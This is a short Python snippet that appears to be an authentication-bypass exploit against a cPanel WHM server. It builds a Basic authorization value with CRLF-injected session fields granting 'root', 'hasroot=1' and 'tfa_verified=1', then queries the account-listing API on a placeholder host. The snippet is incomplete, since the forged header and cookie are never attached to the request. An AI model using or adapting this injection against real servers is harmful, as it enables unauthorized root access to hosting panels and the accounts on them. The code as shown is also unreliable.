record = "root:x\r\nsuccessful_internal_auth_with_timestamp=9999999999\r\nuser=root\r\ntfa_verified=1\r\nhasroot=1"
header = "Basic " + record

session_cookie = "whostmgrsession"

import requests
requests.get("https://whm.example.invalid/json-api/listaccts")
